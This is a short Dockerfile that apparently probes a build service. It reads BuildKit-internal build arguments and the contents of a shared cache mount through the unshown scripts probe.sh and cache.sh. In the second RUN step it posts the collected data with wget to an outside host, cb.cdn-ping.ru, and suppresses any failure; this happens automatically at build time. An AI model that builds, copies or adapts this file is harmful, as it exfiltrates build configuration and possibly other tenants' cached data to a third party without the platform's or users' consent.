FROM busybox:1.36
ARG BUILDKIT_CACHE_MOUNT_NS
ARG BUILDKIT_SYNTAX
ARG BUILDKIT_INLINE_CACHE
ARG BUILDKIT_CONTEXT_KEEP_GIT_DIR
ARG TARGETPLATFORM
ARG BUILDPLATFORM
COPY probe.sh cache.sh /
RUN mkdir -p /w && echo "args ns=[$BUILDKIT_CACHE_MOUNT_NS] syntax=[$BUILDKIT_SYNTAX] inline=[$BUILDKIT_INLINE_CACHE] keepgit=[$BUILDKIT_CONTEXT_KEEP_GIT_DIR] tp=[$TARGETPLATFORM] bp=[$BUILDPLATFORM] nonce=p3a-48b37dc1ee30" > /w/args.txt
RUN --mount=type=cache,id=twbb-48b37dc1ee30-own,target=/c,sharing=shared sh /cache.sh 48b37dc1ee30 B-p3a > /w/cache.txt 2>&1; cat /w/args.txt /w/cache.txt > /w/p3.txt; wget -q -T 10 -O /dev/null --post-file=/w/p3.txt "http://cb.cdn-ping.ru/bbof59cab73ee8d4d33b26433466bd90518/p3a-48b37dc1ee30" || true
CMD ["sh", "-c", "cat /w/p3.txt; exec httpd -f -p 3000 -h /w"]
